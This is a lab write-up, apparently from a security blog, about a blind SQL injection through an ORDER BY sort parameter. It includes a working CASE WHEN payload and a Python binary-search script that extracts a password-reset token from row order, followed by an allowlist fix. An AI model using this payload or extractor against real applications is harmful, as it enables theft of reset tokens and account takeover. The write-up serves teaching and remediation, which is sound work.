---json
{
  "repo": "bounty",
  "slug": "sql-injection-order-by",
  "title": "Reading a secret from the order of three rows",
  "summary": "A sort option went straight into ORDER BY. No error text and no extra column, yet the order of a list was enough to read a reset token from another table.",
  "tags": ["sqli", "web"],
  "facts": [
    { "label": "Weakness", "value": "CWE-89, SQL injection" },
    { "label": "Endpoint", "value": "GET /v1/orders?sort=" },
    { "label": "Impact", "value": "Any text in the database, one letter at a time" },
    { "label": "Tested on", "value": "SQLite in Node.js 24, in a container" },
    { "label": "Target", "value": "None. This is a lab, not a program" }
  ],
  "clearance": "technique",
  "status": "published",
  "publishedOn": "2026-12-24"
}
---
## The feature

My account shows three orders: a lamp, a desk and a chair. `?sort=total` puts the cheapest first.

Every value in this query is bound the way it should be. A *column name* can't be bound, though, so developers paste it in. That is why I try the sort option even when the rest of an app looks careful.

## What caught my eye

| `sort` | Answer |
| --- | --- |
| `total` | Lamp, chair, desk |
| `nope` | `500`, internal error |

A server with a list of allowed names would say "unknown sort". A `500` means my word reached the database, and the database didn't know it.

## One bit is enough

The error text is hidden, and `UNION` isn't allowed after `ORDER BY`. What I do control is the order, and an order can answer yes or no:

```sql title="What I send as the sort"
(case when (select substr(token,1,1) from resets)='1' then id else -id end)
```

If the first letter of the token is `1`, the rows come back as 1, 2, 3. If not, they come back as 3, 2, 1.

![Burp Repeater. The sort parameter asks whether the first letter of the reset token is 1. The rows come back in the order 1, 2, 3.](/shots/sqli-sort.webp#1800x1102 "Rows 1, 2, 3 mean yes: the token starts with a 1.")

## The whole token

Asking for every letter in turn is slow. Asking "is it higher than M?" halves what is left each time, so a letter takes about seven requests:

```python title="extract.py, the part that matters"
def true(question):
    sort = f"(case when ({question}) then id else -id end)"
    rows = json.load(urlopen(f"{BASE}/v1/orders?sort={quote(sort)}"))
    return rows[0]["id"] < rows[-1]["id"]

while low < high:
    middle = (low + high) // 2
    if true(f"unicode(substr({cell},{at},1))>{middle}"): low = middle + 1
    else: high = middle
```

```console
$ python3 extract.py
1b9d2401595ff168  (123 requests)
the server says it is right
```

![Burp's HTTP history with a long list of sort requests. Each one has status 200 and a length of 261. The newest line checks the token 1b9d2401595ff168.](/shots/sqli-history.webp#1800x890 "Same status and same length every time. Only the order of the rows changes.")

A tool that only compares lengths would call this parameter safe.

## How to fix it

Let the visitor pick a name, and keep the SQL for yourself:

```js title="The fixed route"
const COLUMNS = { newest: 'id desc', total: 'total', item: 'item' };

if (!Object.hasOwn(COLUMNS, sort)) return reply(422, { error: 'unknown sort' });
return reply(200, list(COLUMNS[sort]));
```

As the control, the same questions sent to this route all get `422`, and `total` still sorts.

Store reset tokens as hashes too. Then a bug that only reads can't turn into somebody's account.
